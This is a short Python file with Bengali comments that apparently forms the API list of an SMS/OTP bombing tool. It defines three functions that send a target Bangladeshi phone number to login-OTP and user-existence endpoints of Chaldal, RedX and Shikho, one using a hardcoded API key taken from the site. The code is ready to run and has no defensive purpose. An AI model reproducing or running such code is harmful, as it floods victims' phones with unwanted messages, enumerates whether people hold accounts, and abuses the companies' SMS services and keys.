import requests

# আপনার টুলে কতটি এপিআই রান করবে
RUNNABLE_ITEMS = 3

# ১. চালডাল এপিআই (আপনার ইনস্পেক্ট করা লেটেস্ট লিঙ্ক)
def api_1(number):
    url = "https://chaldal.com/yolk/api-v4/Auth/RequestOtpVerificationWithApiKey?apiKey=0cAFcWeA7DXgfDnqfebh6bRwtZbO6ow2BEUGlFowlgw13RashprLXUz0y7BDEdkpebwpy3lr8TGkMZ_UnyERC74Pi0yu7"
    data = {
        "phoneNumber": "+880" + number, 
        "otpType": 1, 
        "deviceName": "Android", 
        "deviceToken": ""
    }
    headers = {
        "Content-Type": "application/json",
        "Referer": "https://chaldal.com/"
    }
    try:
        r = requests.post(url, json=data, headers=headers, timeout=10)
        return r.status_code == 200
    except:
        return False

# ২. রেডেক্স এপিআই
def api_2(number):
    url = f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber=880{number}"
    headers = {
        "User-Agent": "Mozilla/5.0",
        "Referer": "https://redx.com.bd/"
    }
    try:
        r = requests.get(url, headers=headers, timeout=10)
        return r.status_code == 200
    except:
        return False

# ৩. শিখো (Shikho) এপিআই - বর্তমানে খুব ভালো কাজ করছে
def api_3(number):
    url = "https://api.shikho.com/v1/auth/send-otp"
    data = {"phone": "0" + number, "type": "login"}
    try:
        r = requests.post(url, json=data, timeout=10)
        return r.status_code == 200
    except:
        return False
